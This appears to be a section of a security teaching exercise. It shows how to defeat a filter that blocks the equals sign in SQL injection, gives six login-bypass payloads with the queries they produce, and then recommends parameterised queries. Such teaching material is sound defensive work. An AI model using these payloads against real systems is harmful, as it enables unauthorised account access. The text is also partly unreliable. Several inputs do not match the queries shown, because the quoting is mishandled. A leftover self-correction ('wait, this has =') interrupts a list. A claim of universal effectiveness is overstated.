# B.4 — Bypassing the Equals-Sign Check

## Defence

The server now inspects each input string for the literal character `=` (the equals sign). The payloads `' OR '1' = '1` and `' OR 'a' = 'a` are both rejected because they contain this character. The check aims to prevent the tautology-based authentication-bypass by blocking the equality comparison operator.

## How to Defeat the Defence

The check is still a **syntactic, character-level filter** that only blocks one specific character. SQL injection relies on *semantics* — achieving a tautological condition — and SQL provides **many operators and constructs** for comparison that do not involve the `=` character. An attacker can substitute any of these to produce functionally identical payloads.

Below are the most effective bypass techniques, ranked by simplicity and universality.

---

### 1. Use the `LIKE` operator

The `LIKE` operator performs pattern matching and accepts the same operand types as `=`. When both sides of `LIKE` are identical plain strings (no wildcards), it is a tautology:

```
Input: ' OR '1' LIKE '1'
```

The resulting query becomes:

```sql
SELECT * FROM users
WHERE username = '' OR '1' LIKE '1';
```

The expression `'1' LIKE '1'` evaluates to `TRUE`. No equals sign is present.

---

### 2. Use the `IN` operator

The `IN` operator tests whether a value matches any value in a given list:

```
Input: ' OR '1' IN ('1', '2', '3')
```

The resulting query:

```sql
SELECT * FROM users
WHERE username = '' OR '1' IN ('1', '2', '3');
```

Since `'1'` is an element of the list, the expression evaluates to `TRUE`.

---

### 3. Use the `IS NOT NULL` construct

`IS NOT NULL` is a **boolean test**, not a comparison using `=`:

```
Input: ' OR 1 IS NOT NULL
```

The resulting query:

```sql
SELECT * FROM users
WHERE username = '' OR 1 IS NOT NULL;
```

The integer literal `1` is never `NULL`, so the expression always evaluates to `TRUE`. This is arguably the cleanest bypass because it introduces no new comparison operator.

---

### 4. Use the `REGEXP` (or `RLIKE`) operator

MySQL-style databases support regular expression matching:

```
Input: ' OR 'a' REGEXP 'a'
```

The pattern `a` matches the string `a`, so the expression evaluates to `TRUE`.

---

### 5. Use the `BETWEEN` operator

`BETWEEN` tests a range; when the value falls within the range, it is a tautology for that value:

```
Input: ' OR 'a' BETWEEN 'a' AND 'z'
```

For single lowercase letters, `'a'` falls between `'a'` and `'z'`, so the expression is `TRUE`. A more universal variant:

```
Input: ' OR 1 BETWEEN 0 AND 100
```

---

### 6. Use `<>` or `!=` with a known-different value

While `=` creates a *same-value* tautology, the inequality operators can create a *different-value* tautology:

```
Input: ' OR 'abc' <> 'xyz'
```

Since `'abc'` is demonstrably not equal to `'xyz'`, the expression `'abc' <> 'xyz'` evaluates to `TRUE`.

---

## Why These Bypasses Work

The root problem is identical to the one in B.3: the defence inspects the **raw characters** of the input rather than the **semantics** of the resulting SQL expression. The attacker does not need to use `=` to construct a tautology. SQL offers a rich set of operators (`LIKE`, `IN`, `IS NOT NULL`, `REGEXP`, `BETWEEN`, `<>`, `!=`, `>`, `<`, etc.) and functions, each of which can produce a tautological condition. A single-character blacklist is a fundamentally flawed defence against an attack that operates on **logical semantics**, not byte patterns.

Moreover, even if a web service were to block *all* comparison operators, an attacker could still use:

- **`CASE WHEN` expressions**: `' OR CASE WHEN 1 = 1 THEN 1 ELSE 0 END` — wait, this has `=`.
- Better: `' OR CASE WHEN 1 IS NOT NULL THEN 1 ELSE 0 END`

## Robust Mitigation

The only truly robust defence against SQL injection is to eliminate string concatenation of user input into SQL queries entirely:

1. **Parameterised queries (prepared statements)** — user input is transmitted to the database as data, never as part of the SQL syntax. No amount of operator substitution matters because the input is never interpreted as SQL.
2. **Input validation with an allowlist** — rejecting any input that does not match a strict, expected pattern (e.g., alphanumeric usernames of a specific length). This complements, but does not replace, parameterisation.

## Conclusion

The simplest and most universally effective bypass is the `IS NOT NULL` variant (`' OR 1 IS NOT NULL`), which introduces no new comparison operator and works across all SQL databases. The broader lesson is that **character-level blacklists are ineffective** against SQL injection: the attack surface is the SQL language's full semantics, not any single character or operator.
